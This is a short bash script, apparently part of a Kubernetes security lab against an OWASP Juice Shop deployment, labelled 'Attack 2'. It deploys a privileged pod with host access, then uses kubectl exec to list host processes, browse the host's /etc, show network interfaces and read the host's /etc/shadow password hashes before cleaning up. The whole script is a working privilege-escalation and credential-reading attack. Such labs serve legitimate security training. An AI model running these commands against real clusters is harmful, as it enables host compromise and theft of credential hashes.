#!/bin/bash
echo "=== Attack 2: Creating Privileged Pod with Host Access ==="
echo ""
echo "Attempting to create privileged pod..."
kubectl apply -f manifests/attacks/privileged-pod.yaml

echo ""
echo "Waiting for pod to be ready..."
kubectl wait --for=condition=Ready pod/privileged-pod -n juiceshop --timeout=60s

echo ""
echo "--- Testing privileged access ---"
echo "1. Checking if we can see host processes:"
kubectl exec -n juiceshop privileged-pod -- ps aux | head -20

echo ""
echo "2. Checking host filesystem access:"
kubectl exec -n juiceshop privileged-pod -- ls -la /host/etc | head -10

echo ""
echo "3. Checking network capabilities:"
kubectl exec -n juiceshop privileged-pod -- ip addr show

echo ""
echo "4. Attempting to read host's /etc/shadow:"
kubectl exec -n juiceshop privileged-pod -- cat /host/etc/shadow 2>&1 | head -5

echo ""
echo "Cleanup..."
kubectl delete -f manifests/attacks/privileged-pod.yaml
